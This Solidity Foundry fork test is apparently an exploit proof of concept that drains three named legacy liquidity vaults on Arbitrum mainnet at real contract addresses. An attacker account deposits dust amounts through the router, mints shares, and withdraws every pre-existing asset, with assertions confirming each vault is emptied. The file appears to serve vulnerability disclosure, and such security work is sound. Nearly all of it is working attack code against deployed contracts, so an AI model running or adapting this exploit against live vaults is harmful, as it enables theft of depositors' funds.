// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";
import "forge-std/console2.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function deposit() external payable;
    function transfer(address, uint256) external returns (bool);
}

interface IVault {
    function totalLiquidity0() external view returns (uint256);
    function totalLiquidityNFT() external view returns (uint256);
    function getVaultAmounts() external view returns (uint256, uint256);
    function current(address) external view returns (uint256);
    function router() external view returns (address);
    function token0() external view returns (address);
    function token1() external view returns (address);
    function mint(uint256, uint256, uint256, address) external;
}

interface IRouterLegacy {
    struct AddLiquidityData {
        uint256 a0;
        uint256 a1;
        uint256 a2;
        uint256 a3;
        uint256 a4;
        address vault;
        address recipient;
        address gauge;
    }
    struct RemoveLiquidityData {
        uint256 burnAmount;
        uint256 a1;
        uint256 a2;
        address vault;
        address receiver;
        address gauge;
        bool flag;
    }
    function addLiquidity(AddLiquidityData calldata) external;
    function removeLiquidity(RemoveLiquidityData calldata) external;
}

contract Ex104ForkTest is Test {
    IRouterLegacy constant ROUTER = IRouterLegacy(0xb02f47f326586a78c0a4b77762a068adF1aE12aD);
    address constant WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant ARB  = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant VAULT0 = 0xC0CD6C42Ab4535E012Ffa9BC98469073b20eC450; // ARB/USDC
    address constant VAULT2 = 0x4491DBE73BCdabda37e7af060C5cA88A440aAc51; // WETH/ARB
    address constant VAULT4 = 0xDE28B7760bded7A8F3807e71A735Ed0eea6BAC59; // WBTC/WETH
    address constant VAULT_V2 = 0xa02D1ecBE8EeFaF7D64871eE0aE6404318dF9702; // v2 router vault (negative control)

    address attacker = address(0xBEEF);

    function setUp() public {
        vm.createSelectFork(vm.envOr("FORK_URL", string("https://arb1.arbitrum.io/rpc")), 536384515);
        vm.deal(attacker, 10 ether);
        // WETH
        vm.startPrank(attacker);
        IERC20(WETH).deposit{value: 0.01 ether}();
        IERC20(WETH).approve(address(ROUTER), type(uint256).max);
        IERC20(ARB).approve(address(ROUTER), type(uint256).max);
        IERC20(WBTC).approve(address(ROUTER), type(uint256).max);
        IERC20(USDC).approve(address(ROUTER), type(uint256).max);
        vm.stopPrank();
        // acquire dust seed tokens from whale accounts via impersonation (test/fork only)
        vm.prank(0xC6F780497A95e246EB9449f5e4770916DCd6396A);
        IERC20(ARB).transfer(attacker, 10 ether);
        vm.prank(0x2f5e87C9312fa29aed5c179E456625D79015299c);
        IERC20(WBTC).transfer(attacker, 100000);
        vm.prank(0xc473e2aEE3441BF9240Be85eb122aBB059A3B57c);
        IERC20(USDC).transfer(attacker, 1000000);
    }

    function _runVault(address vault, uint256 seed0, uint256 seed1) internal returns (uint256 g0, uint256 g1, uint256 gasUsed) {
        address t0 = IVault(vault).token0();
        address t1 = IVault(vault).token1();
        (uint256 a0Before, uint256 a1Before) = IVault(vault).getVaultAmounts();
        uint256 b0 = IERC20(t0).balanceOf(attacker);
        uint256 b1 = IERC20(t1).balanceOf(attacker);
        uint256 g = gasleft();
        vm.startPrank(attacker);
        ROUTER.addLiquidity(IRouterLegacy.AddLiquidityData({
            a0: seed0, a1: seed1, a2: 0, a3: 0, a4: 0,
            vault: vault, recipient: attacker, gauge: address(0)
        }));
        uint256 cur = IVault(vault).current(attacker);
        console2.log("  after add attacker t0/t1", IERC20(t0).balanceOf(attacker), IERC20(t1).balanceOf(attacker));
        (uint256 va0, uint256 va1) = IVault(vault).getVaultAmounts();
        console2.log("  after add vault assets t0/t1", va0, va1);
        uint256 gmid = gasleft();
        ROUTER.removeLiquidity(IRouterLegacy.RemoveLiquidityData({
            burnAmount: cur, a1: 0, a2: 0, vault: vault, receiver: attacker,
            gauge: address(0), flag: false
        }));
        vm.stopPrank();
        uint256 gend = gasleft();
        gasUsed = g - gend;
        uint256 b0After = IERC20(t0).balanceOf(attacker);
        uint256 b1After = IERC20(t1).balanceOf(attacker);
        g0 = b0After - b0;
        g1 = b1After - b1;
        (uint256 a0After, uint256 a1After) = IVault(vault).getVaultAmounts();
        console2.log("vault", vault);
        console2.log("  pre-existing assets t0/t1", a0Before, a1Before);
        console2.log("  seed spent t0/t1 (net delta includes profit)", seed0, seed1);
        console2.log("  current minted", cur, "totalLiquidity0 after seed", IVault(vault).totalLiquidity0());
        console2.log("  net attacker delta t0", g0, "t1", g1);
        console2.log("  vault assets after", a0After, a1After);
        console2.log("  totalLiquidityNFT after", IVault(vault).totalLiquidityNFT());
        console2.log("  gas approx", gasUsed, "addGas", g - gmid);
        console2.log("  removeGas", gmid - gend);
        assertEq(a0After, 0, "vault t0 not drained");
        assertEq(a1After, 0, "vault t1 not drained");
        assertEq(IVault(vault).totalLiquidityNFT(), 0, "position NFT not burned");
        // net profit must equal pre-existing assets modulo rounding (seed is returned inside payout)
        assertApproxEqAbs(g0, a0Before, 2, "t0 profit mismatch");
        assertApproxEqAbs(g1, a1Before, 2, "t1 profit mismatch");
    }

    function test_drain_all_three_legacy_vaults() public {
        (uint256 p00, uint256 p01,) = _runVault(VAULT0, 1e16, 2059);      // 0.01 ARB + 2059 USDC units
        (uint256 p20, uint256 p21,) = _runVault(VAULT2, 1e15, 1e18);      // 0.001 WETH desired + 1 ARB
        (uint256 p40, uint256 p41,) = _runVault(VAULT4, 148, 1e15);       // 148 WBTC sats + 0.001 WETH
        console2.log("TOTAL net profit t0 units", p00 + p20 + p40);
        console2.log("TOTAL net profit t1 units (mixed tokens)", p01 + p21 + p41);
    }

    function test_negative_control_non_router_and_v2() public {
        // 1) direct mint is gated to router ("NR")
        vm.prank(attacker);
        vm.expectRevert(bytes("NR"));
        IVault(VAULT2).mint(0, 0, 1, attacker);
        // 2) v2 vault has nonzero totalLiquidity0 and cannot be zero-initialized by this path
        assertGt(IVault(VAULT_V2).totalLiquidity0(), 0);
        assertEq(IVault(VAULT_V2).router(), 0x79A5ff6f838aBf6C1a54170242A53a733EfCB47a);
        // 3) legacy vault path requires the minter role only for the router
        assertEq(IVault(VAULT2).router(), address(ROUTER));
    }
}
